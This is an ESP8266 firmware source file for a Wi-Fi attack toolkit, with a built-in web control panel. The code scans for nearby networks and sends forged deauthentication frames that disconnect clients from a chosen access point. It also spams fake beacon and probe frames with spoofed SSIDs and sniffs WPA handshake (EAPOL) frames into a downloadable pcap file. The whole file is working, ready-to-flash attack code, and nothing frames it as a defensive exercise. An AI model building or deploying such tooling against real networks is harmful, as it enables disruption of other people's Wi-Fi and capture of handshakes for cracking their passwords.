#include <ESP8266WiFi.h>
#include <ESPAsyncWebServer.h>

extern "C" {
  #include "user_interface.h"
}

// ============ Config ============
const char* AP_SSID = "AxionToolkit";
const char* AP_PASS = "axion1234";
const int   AP_CHANNEL = 1;

AsyncWebServer server(80);

// ============ State ============
bool deauthActive  = false;
bool beaconActive  = false;
bool probeActive   = false;
bool captureActive = false;
bool haveTarget    = false;
bool snifferRunning= false;

uint8_t targetBssid[6];
uint8_t targetChannel = AP_CHANNEL;

uint32_t pktCount   = 0;
uint32_t eapolCount = 0;
bool eapolSeen[4]   = {false,false,false,false};

unsigned long lastDeauth = 0;
unsigned long lastBeacon = 0;
unsigned long lastProbe  = 0;

// ============ PCAP Buffer ============
#define PCAP_MAX 16384
uint8_t* pcapBuf = nullptr;
size_t   pcapLen = 0;

// ============ POST Body Buffer ============
char   postBuf[512];
size_t postPos = 0;

// ============ Forward Declarations ============
void snifferCb(uint8_t* buf, uint16_t len);
void enableSniffer();
void disableSniffer();
bool isEapol(const uint8_t* buf, uint16_t len, int* msgNum);
void writePcapHeader();
void writePcapPacket(const uint8_t* data, uint16_t len);
void sendDeauth(uint8_t* bssid);
void sendBeacon(const char* ssid);
void sendProbe(const char* ssid);
String jsonEscape(const String& s);
bool collectPostBody(uint8_t* data, size_t len, size_t index, size_t total);
void setupWeb();

// ============ Modern Web UI ============
const char INDEX_HTML[] = R"rawliteral(
<!doctype html>
<html><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AXION Toolkit</title>
<style>
  :root {
    --bg: #0d1117; --panel: #161b22; --text: #c9d1d9; --text-muted: #8b949e;
    --border: #30363d; --primary: #58a6ff; --danger: #f85149; --success: #3fb950; --warn: #d29922;
  }
  * { box-sizing: border-box; }
  body { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Helvetica, Arial, sans-serif;
         background: var(--bg); color: var(--text); margin: 0; padding: 20px; }
  h1 { font-size: 20px; border-bottom: 1px solid var(--border); padding-bottom: 10px; margin-top: 0; }
  .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(300px, 1fr)); gap: 20px; margin-bottom: 20px; }
  .card { background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 16px; }
  .card h2 { font-size: 14px; margin: 0 0 12px 0; color: var(--text-muted); text-transform: uppercase; letter-spacing: 0.5px; }
  .btn-group { display: flex; flex-wrap: wrap; gap: 8px; }
  button { background: #21262d; color: var(--text); border: 1px solid var(--border); padding: 8px 12px;
           border-radius: 6px; cursor: pointer; font-size: 13px; transition: 0.2s; }
  button:hover { background: var(--border); }
  button.primary { background: #238636; border-color: rgba(240,246,252,0.1); color: white; }
  button.primary:hover { background: #2ea043; }
  button.danger { background: #da3633; border-color: rgba(240,246,252,0.1); color: white; }
  button.danger:hover { background: #f85149; }
  button:disabled { opacity: 0.5; cursor: not-allowed; }
  table { width: 100%; border-collapse: collapse; font-size: 13px; }
  th { text-align: left; padding: 10px; border-bottom: 1px solid var(--border); color: var(--text-muted); font-weight: 600; }
  td { padding: 10px; border-bottom: 1px solid var(--border); }
  tr:hover td { background: rgba(255,255,255,0.02); }
  .status-log { font-family: ui-monospace, SFMono-Regular, "SF Mono", Menlo, Consolas, monospace;
                font-size: 12px; background: #000; padding: 10px; border-radius: 6px; height: 120px; overflow-y: auto; border: 1px solid var(--border); }
  .badge { display: inline-block; padding: 2px 6px; border-radius: 12px; font-size: 11px; font-weight: 600; }
  .badge.on { background: rgba(63, 185, 80, 0.15); color: var(--success); border: 1px solid rgba(63, 185, 80, 0.4); }
  .badge.off { background: rgba(248, 81, 73, 0.15); color: var(--danger); border: 1px solid rgba(248, 81, 73, 0.4); }
  .flex-row { display: flex; gap: 20px; align-items: center; flex-wrap: wrap; }
  .flex-row > div { background: var(--bg); padding: 8px 12px; border-radius: 6px; border: 1px solid var(--border); font-size: 12px; }
</style>
</head>
<body>

<h1>AXION &middot; ESP8266 Toolkit</h1>

<div class="grid">
  <!-- Control Card -->
  <div class="card">
    <h2>Wi-Fi Attacks</h2>
    <div class="btn-group">
      <button onclick="toggle('beacon',true)" class="primary">Beacon ON</button>
      <button onclick="toggle('beacon',false)">Beacon OFF</button>
      <button onclick="toggle('probe',true)" class="primary">Probe ON</button>
      <button onclick="toggle('probe',false)">Probe OFF</button>
    </div>
  </div>

  <!-- Status Card -->
  <div class="card">
    <h2>Capture Status</h2>
    <div class="flex-row" id="statusBar">
      <div>Capture: <span id="st-cap" class="badge off">OFF</span></div>
      <div>Deauth: <span id="st-deauth" class="badge off">OFF</span></div>
      <div>Sniffer: <span id="st-sniff" class="badge off">OFF</span></div>
    </div>
    <div style="margin-top: 12px; font-size: 12px; color: var(--text-muted);">
      Packets: <span id="st-pkts">0</span> | EAPOL: <span id="st-eapol">0</span> | Size: <span id="st-bytes">0</span> B
    </div>
  </div>
</div>

<!-- Target List Card -->
<div class="card">
  <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 12px;">
    <h2 style="margin: 0;">Target Networks</h2>
    <div class="btn-group">
      <button id="btnScan" class="primary" onclick="scan()">Scan Networks</button>
      <button onclick="downloadPcap()">Download .pcap</button>
      <button class="danger" onclick="clearPcap()">Clear File</button>
    </div>
  </div>
  <div style="overflow-x: auto;">
    <table id="aps">
      <thead><tr><th>SSID</th><th>BSSID</th><th>CH</th><th>RSSI</th><th>Action</th></tr></thead>
      <tbody><tr><td colspan="5" style="text-align:center; color:var(--text-muted);">Click "Scan Networks" to find targets</td></tr></tbody>
    </table>
  </div>
</div>

<!-- Logs -->
<div class="card">
  <h2>System Log</h2>
  <div class="status-log" id="log"></div>
</div>

<script>
async function scan(){
  const btn = document.getElementById('btnScan');
  const tb = document.querySelector('#aps tbody');
  btn.disabled = true;
  btn.innerText = "Scanning...";
  tb.innerHTML = '<tr><td colspan="5" style="text-align:center;">Scanning radio frequencies...</td></tr>';
  log('Starting WiFi scan...');

  try {
    const r = await fetch('/api/scan');
    if(!r.ok) throw new Error("HTTP " + r.status);
    const j = await r.json();
    
    tb.innerHTML = '';
    if(j.aps.length === 0) {
      tb.innerHTML = '<tr><td colspan="5" style="text-align:center; color:var(--warn);">No networks found. Try moving closer.</td></tr>';
      log('Scan finished: 0 networks found.', 'warn');
    } else {
      j.aps.sort((a,b)=>b.rssi-a.rssi).forEach(a=>{
        const tr=document.createElement('tr');
        tr.innerHTML=`<td>${a.ssid||'<i>(hidden)</i>'}</td><td>${a.bssid}</td>
          <td>${a.ch}</td><td>${a.rssi} dBm</td>
          <td>
            <button onclick="startCapture('${a.bssid}',${a.ch})" class="primary">Capture</button>
            <button onclick="startDeauth('${a.bssid}',${a.ch})" class="danger">Deauth</button>
          </td>`;
        tb.appendChild(tr);
      });
      log(`Scan finished: ${j.aps.length} networks found.`);
    }
  } catch(e) {
    tb.innerHTML = '<tr><td colspan="5" style="text-align:center; color:var(--danger);">Scan failed. Try again.</td></tr>';
    log('Scan error: ' + e.message, 'danger');
  } finally {
    btn.disabled = false;
    btn.innerText = "Scan Networks";
    poll(); // Start polling after scan
  }
}

async function toggle(type,on){
  log(`${type} ${on?'ON':'OFF'} requested...`);
  try {
    await fetch('/api/toggle',{method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({type,on})});
  } catch(e) { log('Toggle error: ' + e, 'danger'); }
}

async function startCapture(bssid,ch){
  log(`Starting capture on ${bssid} (Ch ${ch})...`);
  try {
    await fetch('/api/capture',{method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({start:true,bssid,ch})});
    poll();
  } catch(e) { log('Capture start error: ' + e, 'danger'); }
}

async function startDeauth(bssid,ch){
  log(`Starting Deauth on ${bssid} (Ch ${ch})...`);
  try {
    await fetch('/api/capture',{method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({start:true,bssid,ch})});
    await toggle('deauth',true);
    poll();
  } catch(e) { log('Deauth start error: ' + e, 'danger'); }
}

async function stopCapture(){
  try {
    await fetch('/api/capture',{method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({start:false})});
    log('Capture stopped.');
    poll();
  } catch(e) {}
}

async function downloadPcap(){ window.location='/api/download'; }

async function clearPcap(){ 
  await fetch('/api/clear',{method:'POST'}); 
  log('PCAP buffer cleared.'); 
}

let pollTimer=null;
function poll(){
  if(pollTimer) clearInterval(pollTimer);
  pollTimer=setInterval(async ()=>{
    try{
      const r=await fetch('/api/status'); 
      const s=await r.json();
      
      const updateBadge = (id, val) => {
        const el = document.getElementById(id);
        el.innerText = val ? 'ON' : 'OFF';
        el.className = 'badge ' + (val ? 'on' : 'off');
      };
      
      updateBadge('st-cap', s.capture);
      updateBadge('st-deauth', s.deauth);
      updateBadge('st-sniff', s.sniffer);
      
      document.getElementById('st-pkts').innerText = s.packets;
      document.getElementById('st-eapol').innerText = s.eapol;
      document.getElementById('st-bytes').innerText = s.bytes;
      
    }catch(e){}
  },2000);
}

function log(m, cls){
  const el=document.getElementById('log');
  const color = cls === 'danger' ? 'var(--danger)' : cls === 'warn' ? 'var(--warn)' : 'inherit';
  el.innerHTML = `<div style="color:${color}">[${new Date().toLocaleTimeString()}] ${m}</div>` + el.innerHTML;
}
</script>
</body></html>
)rawliteral";

// ============ Core Logic ============
void enableSniffer(){
  if(snifferRunning) return;
  wifi_set_promiscuous_rx_cb(snifferCb);
  wifi_promiscuous_enable(1);
  snifferRunning = true;
}

void disableSniffer(){
  if(!snifferRunning) return;
  wifi_promiscuous_enable(0);
  wifi_set_promiscuous_rx_cb(nullptr);
  snifferRunning = false;
}

void writePcapHeader() {
  if(!pcapBuf) return;
  struct __attribute__((packed)) {
    uint32_t magic, sigfigs, snaplen, network;
    uint16_t major, minor;
    int32_t  thiszone;
  } hdr = {0xa1b2c3d4, 0, 65535, 105, 2, 4, 0};
  memcpy(pcapBuf, &hdr, sizeof(hdr));
  pcapLen = sizeof(hdr);
}

void writePcapPacket(const uint8_t* data, uint16_t len) {
  if(!pcapBuf) return;
  if(pcapLen + 16 + len > PCAP_MAX) return;
  struct __attribute__((packed)) {
    uint32_t ts_sec, ts_usec, incl_len, orig_len;
  } rec;
  uint32_t now = millis();
  rec.ts_sec  = now / 1000;
  rec.ts_usec = (now % 1000) * 1000;
  rec.incl_len = rec.orig_len = len;
  memcpy(pcapBuf + pcapLen, &rec, sizeof(rec));
  pcapLen += sizeof(rec);
  memcpy(pcapBuf + pcapLen, data, len);
  pcapLen += len;
  pktCount++;
}

bool isEapol(const uint8_t* buf, uint16_t len, int* msgNum) {
  uint16_t hdrLen = 24;
  uint16_t fc = buf[0] | (buf[1] << 8);
  uint8_t type    = (fc >> 2) & 0x3;
  uint8_t subtype = (fc >> 4) & 0xF;
  if(type != 2) return false;
  if(subtype & 0x8) hdrLen += 2;
  if(len < hdrLen + 12) return false;
  const uint8_t* llc = buf + hdrLen;
  if(!(llc[0]==0xAA && llc[1]==0xAA && llc[2]==0x03)) return false;
  if(!(llc[6]==0x88 && llc[7]==0x8E)) return false;
  const uint8_t* eapol = llc + 8;
  if(eapol[1] != 0x03) return false;
  const uint8_t* key = eapol + 4;
  uint16_t ki = (key[1] << 8) | key[2];
  bool ack=ki&0x0080, mic=ki&0x0100, secure=ki&0x0200, install=ki&0x0040;
  if( ack && !mic)                              *msgNum = 1;
  else if( ack &&  mic && !secure && !install)  *msgNum = 2;
  else if( ack &&  mic &&  secure)              *msgNum = 3;
  else if(!ack &&  mic)                         *msgNum = 4;
  else return false;
  return true;
}

void snifferCb(uint8_t* buf, uint16_t len) {
  if(len < 24) return;
  if(!captureActive || !haveTarget) return;
  bool match = false;
  for(int i=0;i<6;i++){
    if((buf[10+i]==targetBssid[i]) || (buf[16+i]==targetBssid[i])) { match=true; break; }
  }
  if(!match) return;
  int msg = 0;
  if(isEapol(buf, len, &msg)) { eapolSeen[msg-1] = true; eapolCount++; }
  writePcapPacket(buf, len);
}

void sendDeauth(uint8_t* bssid) {
  uint8_t pkt[26] = {
    0xC0,0x00,0x00,0x00,
    0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,
    0,0,0,0,0,0, 0,0,0,0,0,0,
    0x00,0x00, 0x07,0x00
  };
  memcpy(&pkt[10], bssid, 6);
  memcpy(&pkt[16], bssid, 6);
  wifi_send_pkt_freedom(pkt, 26, 0);
}

const char* spamSSIDs[] = {"FreeWiFi","Starbucks","Guest","Home","Airport","Public"};

void sendBeacon(const char* ssid) {
  uint8_t pkt[128]; memset(pkt, 0, sizeof(pkt));
  uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  pkt[0] = 0x80;
  memcpy(&pkt[4],  bc, 6);
  for(int i=0;i<6;i++) pkt[10+i] = random(256);
  memcpy(&pkt[16], bc, 6);
  int s = strlen(ssid); if(s > 32) s = 32;
  pkt[36] = 0x00; pkt[37] = s;
  memcpy(&pkt[38], ssid, s);
  wifi_send_pkt_freedom(pkt, 38 + s, 0);
}

void sendProbe(const char* ssid) {
  uint8_t pkt[128]; memset(pkt, 0, sizeof(pkt));
  uint8_t bc[6] = {0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
  pkt[0] = 0x40;
  memcpy(&pkt[4],  bc, 6);
  for(int i=0;i<6;i++) pkt[10+i] = random(256);
  memcpy(&pkt[16], bc, 6);
  int s = strlen(ssid); if(s > 32) s = 32;
  pkt[24] = 0x00; pkt[25] = s;
  memcpy(&pkt[26], ssid, s);
  wifi_send_pkt_freedom(pkt, 26 + s, 0);
}

String jsonEscape(const String& s){
  String o; o.reserve(s.length() + 4);
  for(size_t i=0;i<s.length();i++){
    char c = s[i];
    if(c=='"')       o += "\\\"";
    else if(c=='\\') o += "\\\\";
    else if(c=='\n') o += "\\n";
    else if(c=='\r') o += "\\r";
    else if(c=='\t') o += "\\t";
    else if((uint8_t)c < 0x20) o += ' ';
    else o += c;
  }
  return o;
}

bool collectPostBody(uint8_t* data, size_t len, size_t index, size_t total) {
  if(index == 0) postPos = 0;
  if(postPos + len >= sizeof(postBuf)) {
    size_t room = sizeof(postBuf) - postPos - 1;
    if(room > 0) { memcpy(postBuf + postPos, data, room); postPos += room; }
  } else {
    memcpy(postBuf + postPos, data, len);
    postPos += len;
  }
  if(index + len < total) return false;
  postBuf[postPos] = 0;
  return true;
}

void setupWeb(){
  server.on("/", HTTP_GET, [](AsyncWebServerRequest* r){
    r->send(200, "text/html", INDEX_HTML);
  });

  server.on("/api/scan", HTTP_GET, [](AsyncWebServerRequest* r){
    // স্ক্যান করার আগে স্নিফার বন্ধ করা বাধ্যতামূলক, নাহলে রেডিও কনফ্লিক্ট করে
    bool wasSniffing = snifferRunning;
    if(wasSniffing) disableSniffer(); 
    
    // ESP8266-এ স্ক্যান করার সময় AP মোড কিছুক্ষণের জন্য ডিসকানেক্ট হতে পারে, এটি স্বাভাবিক
    int n = WiFi.scanNetworks(false, true); 
    
    if(wasSniffing) enableSniffer(); 
    
    String json = "{\"aps\":[";
    for(int i=0;i<n;i++){
      if(i) json += ",";
      json += "{\"ssid\":\""; json += jsonEscape(WiFi.SSID(i));
      json += "\",\"bssid\":\""; json += WiFi.BSSIDstr(i);
      json += "\",\"ch\":"; json += String(WiFi.channel(i));
      json += ",\"rssi\":"; json += String(WiFi.RSSI(i));
      json += "}";
    }
    json += "]}";
    r->send(200, "application/json", json);
  });

  server.on("/api/capture", HTTP_POST,
    [](AsyncWebServerRequest* r){}, NULL,
    [](AsyncWebServerRequest* r, uint8_t* data, size_t len, size_t index, size_t total){
      if(!collectPostBody(data, len, index, total)) return;
      String body(postBuf);
      bool start = body.indexOf("\"start\":true") >= 0;

      if(start){
        int p = body.indexOf("\"bssid\":\"");
        unsigned int b[6] = {0,0,0,0,0,0};
        if(p >= 0){
          p += 9;
          sscanf(body.c_str() + p, "%x:%x:%x:%x:%x:%x",
                 &b[0],&b[1],&b[2],&b[3],&b[4],&b[5]);
        }
        for(int i=0;i<6;i++) targetBssid[i] = (uint8_t)b[i];

        int cp = body.indexOf("\"ch\":");
        int ch = (cp >= 0) ? atoi(body.c_str() + cp + 5) : AP_CHANNEL;
        if(ch < 1 || ch > 14) ch = AP_CHANNEL;
        targetChannel = (uint8_t)ch;

        if(!pcapBuf) pcapBuf = (uint8_t*)malloc(PCAP_MAX);
        if(!pcapBuf){
          r->send(500, "application/json", "{\"error\":\"malloc failed\"}");
          return;
        }
        writePcapHeader();
        pktCount = 0; eapolCount = 0;
        memset(eapolSeen, 0, sizeof(eapolSeen));

        disableSniffer();
        wifi_set_channel(ch);
        delay(80);
        haveTarget    = true;
        captureActive = true;
        enableSniffer();
      } else {
        captureActive = false;
        disableSniffer();
        wifi_set_channel(AP_CHANNEL);
        delay(50);
        enableSniffer();
      }
      r->send(200, "application/json", "{\"ok\":true}");
    });

  server.on("/api/toggle", HTTP_POST,
    [](AsyncWebServerRequest* r){}, NULL,
    [](AsyncWebServerRequest* r, uint8_t* data, size_t len, size_t index, size_t total){
      if(!collectPostBody(data, len, index, total)) return;
      String body(postBuf);
      bool on = body.indexOf("\"on\":true") >= 0;
      if(body.indexOf("\"type\":\"deauth\"") >= 0) deauthActive = on;
      else if(body.indexOf("\"type\":\"beacon\"") >= 0) beaconActive = on;
      else if(body.indexOf("\"type\":\"probe\"") >= 0) probeActive = on;
      r->send(200, "application/json", "{\"ok\":true}");
    });

  server.on("/api/status", HTTP_GET, [](AsyncWebServerRequest* r){
    String j = "{";
    j += "\"deauth\":";  j += deauthActive   ? "true" : "false";
    j += ",\"beacon\":"; j += beaconActive   ? "true" : "false";
    j += ",\"probe\":";  j += probeActive    ? "true" : "false";
    j += ",\"capture\":";j += captureActive  ? "true" : "false";
    j += ",\"sniffer\":";j += snifferRunning ? "true" : "false";
    j += ",\"packets\":";j += String(pktCount);
    j += ",\"eapol\":";  j += String(eapolCount);
    j += ",\"bytes\":";  j += String((unsigned)pcapLen);
    j += "}";
    r->send(200, "application/json", j);
  });

  server.on("/api/download", HTTP_GET, [](AsyncWebServerRequest* r){
    if(!pcapBuf || pcapLen == 0){
      r->send(404, "text/plain", "no capture");
      return;
    }
    AsyncWebServerResponse* resp = r->beginResponse(
      "application/vnd.tcpdump.pcap", pcapLen,
      [](uint8_t* buffer, unsigned int maxLen, unsigned int index) -> unsigned int {
        if(index >= pcapLen) return 0;
        size_t remaining = pcapLen - index;
        size_t toSend = (remaining < maxLen) ? remaining : maxLen;
        memcpy(buffer, pcapBuf + index, toSend);
        return (unsigned int)toSend;
      });
    resp->addHeader("Content-Disposition", "attachment; filename=\"capture.pcap\"");
    r->send(resp);
  });

  server.on("/api/clear", HTTP_POST, [](AsyncWebServerRequest* r){
    pcapLen = 0; pktCount = 0; eapolCount = 0;
    memset(eapolSeen, 0, sizeof(eapolSeen));
    r->send(200, "application/json", "{\"ok\":true}");
  });

  server.begin();
}

void setup(){
  Serial.begin(115200);
  delay(400);
  Serial.println("\n\n=== AXION TOOLKIT BOOT ===");

  WiFi.persistent(false);
  WiFi.mode(WIFI_AP_STA);

  bool ok = WiFi.softAP(AP_SSID, AP_PASS, AP_CHANNEL, 0, 4);
  Serial.printf("[AP] ok=%d  ip=%s\n", ok, WiFi.softAPIP().toString().c_str());
  
  delay(600);
  setupWeb();
  
  delay(400);
  enableSniffer();
}

void loop(){
  unsigned long now = millis();

  if(deauthActive && haveTarget && now - lastDeauth > 2000){
    sendDeauth(targetBssid); lastDeauth = now;
  }
  if(beaconActive && now - lastBeacon > 500){
    sendBeacon(spamSSIDs[random(6)]); lastBeacon = now;
  }
  if(probeActive && now - lastProbe > 200){
    sendProbe(spamSSIDs[random(6)]); lastProbe = now;
  }
  delay(10);
}
